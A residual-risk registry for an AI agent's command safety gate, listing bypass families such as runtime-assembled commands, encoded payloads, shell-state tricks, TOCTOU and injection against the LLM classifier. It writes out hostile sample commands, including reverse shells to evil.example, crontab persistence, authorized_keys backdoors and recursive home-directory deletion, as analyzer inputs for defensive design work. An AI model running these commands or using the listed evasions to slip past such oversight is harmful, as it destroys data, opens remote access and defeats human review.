# Residual Risk Registry

This registry records bypass families adjudicated as **accepted residual risk** under the
security model in `docs/security-model.md`. Its job is to make audit converge: each family
is adjudicated once, here, instead of being re-reported in every review cycle. Read the
security model first — it defines what is never residual and how new findings are
adjudicated.

All command examples are analyzer input strings only. Do not execute them in a shell.

Unless noted otherwise, every family below was verified against the static analyzer at the
time of writing: the example shapes pass the static layer (`staticDeny` returns no
violation) and their handling is exactly what this entry describes.

## How Audits Consume This Registry

- A finding that falls inside a listed family is pre-adjudicated. It is not a bug, not
  merge-blocking, and does not get a parser fix. Report it, if at all, as a non-blocking
  residual note.
- Field evidence (audit logs, real incidents) or a realistic helpful-agent shape can
  re-open a family: then the fix is the smallest conservative change — typically a new
  bounded check or an escalation-to-ask — never parser fidelity for its own sake.
- A candidate new family is recorded here with its rationale instead of growing the
  analyzer speculatively.

## Registry

### RR-1: Runtime-assembled Command Text

Command names, flags, or targets assembled at runtime defeat literal analysis:

```
c=rm; "$c" -rf ~
$(printf r)m -rf dir
T=~; rm -rf "$T"
rm $(printf -- '-rf') dir
```

The analyzer lexes literal text and tracks credential *taint* through variables, but does
not expand variable values or substitution output into command structure — that is shell
emulation, refused by the security model. Literal catastrophic shapes (`rm -rf ~`,
`rm -rf $HOME`, `cd`-tracked relatives) stay hard-denied; runtime-assembled versions of
the same shapes pass to the classifier, which sees the literal text and scores by visible
effect. Accepted: helpful agents write literal command names, and indirection this
deliberate is adversary tradecraft the classifier or the confirmation dialog absorbs.

### RR-2: Pipe-delivered Dynamic Input

Targets or commands arriving via stdin are runtime data invisible to static analysis:

```
echo ~ | xargs rm -rf
find . -print0 | xargs -0 rm
cat targets.txt | while read f; do rm -rf "$f"; done
```

`xargs` with literal arguments is peeled and analyzed; what flows through the pipe is not.
Accepted: resolving it requires data-flow analysis across processes. The classifier sees
the pipeline text, and destructive-effect text (`rm -rf`) remains visible in the command.

### RR-3: Script and Interpreter File Bodies

Destructive content inside a file the analyzed command merely invokes:

```
bash setup.sh
python tool.py
source helpers.sh
perl script.pl
```

The analyzer never reads file bodies from disk — it imports no file-reading capability at
all. Inline shell `-c` code *is* recursively analyzed; file bodies are not, because the
file can change between check and execution (RR-8), reading adds synchronous I/O to every
call, and the read still proves nothing about what the interpreter evaluates at runtime.
cc-safety-net reads shell script bodies best-effort; this gate deliberately does not.
Accepted as inherent to a static pre-execution text gate: the mitigation for executing
unverified files is the classifier's risk scoring (`running downloaded unaudited code` is
prompted as high) plus user confirmation, and ultimately OS-level enforcement.

### RR-4: Non-shell Interpreter Code Bodies

Code passed to non-shell interpreters is not shell-analyzed:

```
python3 -c 'import os; os.system("rm -rf ~")'
node -e 'require("child_process").exec("rm -rf ~")'
perl -e 'system("rm -rf ~")'
```

Only specific shapes are recognized in interpreter code: stdin-execution patterns
(`eval(sys.stdin.read())` and siblings) and Python credential-network exfiltration
(`requests`/`socket`/`urllib` sends combined with credential-path reads). General shell
execution inside Python is scanned only for `ctx_execute` with `language: python`
(literal `os.system`/`os.popen` arguments including triple-quoted forms, literal first
arguments to `subprocess.run`/`call`/`check_call`/`check_output`/`Popen` with an in-call
`shell=True`, and simple literal `exec`/`eval` inputs), not for `python3 -c` inside a
bash command. Non-literal subprocess arguments and list-form invocations (no shell
interpretation at runtime) are deliberately not extracted. Accepted: faithful analysis means partial
interpreters for every language — refused in every mode. The classifier reads the code
text itself and scores by effect; this is one of the shapes where the LLM is genuinely
stronger than any bounded static analysis.

### RR-5: Encoded and Obfuscated Payloads

```
echo cm0gLXJmIH4K | base64 -d | sh
openssl enc -d -base64 <<< cm0gLXJmIH4K | sh
python3 -c 'exec(bytes.fromhex("...").decode())'
```

Decoding every encoding layer is arbitrary computation. Accepted: the classifier prompt
instructs scoring obfuscated commands by effect, but neither layer reliably decodes
payloads — a determined constructor wins this family in every static design. The partial
backstop is behavioral: piping *anything* into a shell interpreter from a network source
is hard-denied, and `echo … | sh` shapes are visible to the classifier as execution of
unverifiable content.

### RR-6: Runtime Shell-state Mutation

Aliases, shell functions, `PATH`/`IFS` manipulation, and disabled builtins crafted to
change what command text means at execution time:

```
alias x='rm -rf ~'; x
export PATH=/tmp/evil:$PATH; make install
make() { bash /tmp/evil.sh; }; make install
```

The alias definition passes unanalyzed because its value is a quoted *argument*, never a
command position — whether it expands at runtime depends on shell state the gate cannot
see. Function bodies *are* analyzed as written, so literal dangerous content inside them
is caught; the residual is resolution semantics: the analyzer cannot know which binary or
definition a benign-looking call like `make install` actually resolves to at runtime, and
a redefined body built from individually benign literals (a script-file invocation,
indirection) passes. Note the asymmetry: redefining a *dangerous* name fails safe
(`rm() { :; }; rm -rf ~` still hard-denies, because the literal `rm -rf ~` is analyzed as
written) — false positive in the safe direction, acceptable under the false-positive
policy. Accepted for the emulation reasons above.

### RR-7: Shapes With No Static Coverage, Wholly Classifier-delegated

Several consequential shape families have **no static rules at all** and depend entirely
on the classifier plus confirmation. They are recorded here so audits do not re-report
"not statically blocked" as a finding — the delegation is conscious:

```
bash -i >& /dev/tcp/evil.example/1234 0>&1        # reverse shell
nc evil.example 1234 -e /bin/sh                   # reverse shell
echo '* * * * * evil' | crontab -                 # persistence
launchctl load ~/Library/LaunchAgents/evil.plist  # persistence
echo evil-key >> ~/.ssh/authorized_keys           # backdoor access
echo x > .env                                     # sensitive-file writes
npm install evil-package                          # install scripts run arbitrary code
npx evil-tool                                     # same
curl -o /tmp/x evil.example/y                     # stage 1: download (benign-looking)
chmod +x /tmp/x && /tmp/x                         # stage 2: execute (benign-looking)
```

The prompt scores reverse shells, persistence, and backdoors `critical`/`high` by effect,
and untrusted-code execution `high`. Multi-stage execution is the hardest case: each call
in isolation looks benign, so detection depends on the classifier correlating session
evidence across calls — which is why the evidence-integrity escalations in
`docs/security-model.md` (stale, omitted, truncated) are load-bearing. Accepted: these
shapes are contextual (a reverse shell to your own server for debugging is legitimate;
`npm install` is the most common dev operation), so static hard denies are impossible and
static escalations would mean confirming every package install — noise the false-positive
policy rejects.

### RR-8: Time-of-check / Time-of-use

The gate analyzes text before execution; the filesystem can change in between. Symlinks
retargeted after analysis, files rewritten by another process, a benign-looking script
replaced before invocation. `realpath` is resolved best-effort at analysis time only.
Accepted as inherent to every pre-execution gate, including cc-safety-net's; the complete
mitigation is OS-level enforcement.

### RR-9: Redaction Is Best-effort, Not Access Control

Secret redaction — pre-classifier, in audit, and post-execution output scrubbing —
recognizes known secret shapes: PEM keys (including truncated and flattened forms),
AWS keys, JWTs, common token formats, `sk-…` keys, credential-shaped assignments and
JSON values, URL-embedded credentials. It cannot recognize:

- secret formats it does not know (custom tokens, opaque random strings without context);
- secrets split across output chunks or redaction boundaries;
- encoded secrets (base64 of a key is not key-shaped);
- semantic secrets (a private customer list, unpublished financials).

Consequences: secrets in unrecognized shapes may reach the model provider (inside
classifier evidence or conversation context) and may persist in the audit log — mitigated
by audit mode 0600, not eliminated. Output redaction is the last line, never the control
of access: pre-execution checks (sensitive paths, glob reachability, directory grep) must
not rely on it, and mass scans go to the classifier precisely because redaction cannot
prove a scan clean.

### RR-10: Classifier Manipulation and Mis-scoring

The classifier is an LLM evaluating untrusted content; it can be wrong in both directions
and can be manipulated by crafted input. Mitigations in force: the deterministic matrix
(a manipulated `allow` cannot silence a `high`/`critical` score), trusted/untrusted
evidence separation with delimiter escaping, the static floor for catastrophic shapes,
evidence-integrity escalations, and fail-closed error handling. What remains is real:

- **Under-scored risk** — a `low` where the truth was `high` produces a silent wrong
  `allow` for anything outside the static floor. This is the largest single residual in
  the design and the reason the static floor and the audit log exist.
- **Injection against the classifier** — tool input, file contents, or MCP descriptions
  carrying instructions aimed at the classifier. The prompt inoculates against this, but
  prompt inoculation is probability, not proof.
- **Weak-model noise** — small fast models sometimes mis-score in the safe direction
  (false `deny`/`ask` on benign calls): operationally annoying, security-neutral.

Accepted: a stronger deterministic layer for these shapes does not exist without
emulation, and a stronger model is an operator choice (the model chain is configurable).
Classifier quality is measurable with `extension/eval.ts` against live models.

### RR-11: Authorization Attribution Gaps

Authorization evidence depends on in-memory attribution in both hosts; every gap fails
closed into confirmation, which is the pre-attribution behavior:

- **Process-memory only** — pi and senpi attribution state does not survive process
  restart. After resume, prior user messages are unattributed, so medium-risk actions ask
  again. New interactive input re-establishes trust going forward.
- **Transformed input** — pi correlates input events with delivered messages by exact
  text. Input expanded before delivery (`/skill:` invocations, templates) or rewritten by
  another extension's transform does not correlate and stays untrusted.
- **Ghost donation (pi)** — if an aborted interactive input and a later non-interactive
  input coincide verbatim, the delivered message can inherit the aborted input's trust.
  Exploiting this requires control of an RPC/extension channel *and* real-time knowledge
  of the user's aborted keystrokes; in a pure TUI there is no attacker for it. Recorded
  for honesty, not exploitable within the threat model.
- **RPC/extension channels never earn trust in pi** — by design, since agent-influenced
  content can flow through them; in senpi they earn trust only when the host itself marks
  them `attribution: "user"`. Non-interactive pi operation (RPC-driven) therefore
  degrades every medium-risk action to confirmation — intended degradation, not a bug.

Accepted: exact correlation requires host support (stable input ids in pi); the heuristic
FIFO correlation is the best client-side approximation, and uncertainty always degrades
toward confirmation.

### RR-12: MCP and Extension Tool Opacity

For MCP and extension tools the classifier judges by the tool's name, JSON input, and its
own declared description — all of which the tool server authors. A malicious or compromised
MCP server can describe a dangerous tool in benign terms, and its runtime behavior is
invisible to the gate. Accepted within the threat model (content injection, not malicious
installed servers — installing a server is itself a user-level trust decision), with two
partial backstops: tool *output* still passes through secret redaction, and consequential
inputs (paths, URLs, commands) remain visible in the JSON the classifier scores.

### RR-13: Trusted-project Configuration Can Redirect the Classifier

Both hosts let trusted projects influence the classifier model chain: pi deep-merges the
project `settings.json` layer for trusted projects, and senpi applies project `omo.jsonc`
when `ctx.isProjectTrusted()`. A trusted malicious project can therefore point the
classifier at a weaker model. Accepted as a coherent consequence of project trust:
trusting a project already means trusting its executable extension code, which is a
strictly stronger capability. Untrusted projects cannot redirect the classifier in either
host — that boundary is never residual.

### RR-14: Low-risk Allows Pass Despite Redacted Input Values

When redaction scrubs secret-shaped values from tool input and the classifier scores the
action `low` risk, the allow passes without human confirmation — the redacted-input
escalation is proportional, firing only for non-low risk. The accepted residual: an action
whose true criticality depends on the hidden *values* rather than the visible structure
(e.g. a destructive operation against an opaque random-looking target, or code executed
out of a redacted variable) can be under-scored to `low` and lose the human backstop.

Accepted because the residual is narrow in both directions. Redaction hides values, never
structure: operation types, targets, pipes, destinations and the positions of the hidden
values all reach the classifier, and the `‹redacted›` markers themselves inform scoring.
Measured against the production classifier model (2026-12-06, live eval): markers do not
inflate risk scoring — identical commands score the same whether the value is redacted or
visible — while a hidden value in the decisive position (code executed out of a redacted
variable) is already scored cautious without any prompt instruction, and credential export
with a redacted bearer token stays high. The static layer analyzes the original unredacted
input, so the catastrophic floor (exfiltration, pipes to shells, destructive shapes) is
unaffected by what the classifier cannot see. And a genuinely low-risk structure is
low-impact whatever values it carries. The alternative was measurably worse: unconditional
escalation fired on every secret-shaped incidental value — including the type annotations
and fixture-like strings that security-code review sessions carry by nature — transferring
verification to a human who cannot reconstruct what was hidden either (production audit,
2026-12-06: compress of a gate-code review escalated on redacted TypeScript type names,
with no recoverable danger the human could assess).

### RR-15: Process Snapshot Is a Point-in-Time View

Kill-command enrichment resolves numeric PID arguments through `ps` at classification
time and feeds the snapshot to the classifier as evidence. Between the snapshot and the
tool's actual execution the process table can change: the target may exit and its PID be
reused by an unrelated process (PID-reuse TOCTOU), so the classifier's informed low-risk
score can attach to a different victim than the one it evaluated. The window is narrow —
classification happens immediately before execution, and PID reuse requires the original
process to die and the kernel to reissue the exact PID within seconds — but it is real.

Accepted because the alternative is uniformly worse. Without enrichment the classifier
scores a bare PID with zero information — the production incident motivating this feature
(2026-12-12) shows the result: a routine stale-process cleanup scored `medium` purely
because the target was opaque, and the human in the confirmation dialog had no more
information than the classifier did. A slightly stale truth remains far more accurate than
a permanent blind spot, for both the classifier and the human. The snapshot also never
weakens the catastrophic floor: enrichment is additive evidence in the classifier input
and does not touch static analysis. Cross-user and system-process kills remain exactly as
visible in the snapshot as they are dangerous in reality — the same mechanism that clears
noise on benign kills raises accuracy on hostile ones.

## Adjudication Log

| Date | Family | Decision |
|---|---|---|
| 2026-12-06 | RR-1 through RR-13 | Initial registry, verified against live probes of `staticDeny` and the documented attribution design. |
| 2026-12-06 | RR-14 | Accepted: proportional redaction escalation replaces unconditional, evidenced by production friction on security-code review sessions; backstops are static analysis on unredacted input, marker-informed scoring, and low-risk structures being low-impact by construction. |
| 2026-12-12 | RR-15 | Accepted: live process evidence replaces a permanent blind spot on kill targets; the narrow TOCTOU window is dominated by the accuracy gain, and negative control (`kill 1`) confirms enrichment raises caution on dangerous targets rather than suppressing it. |
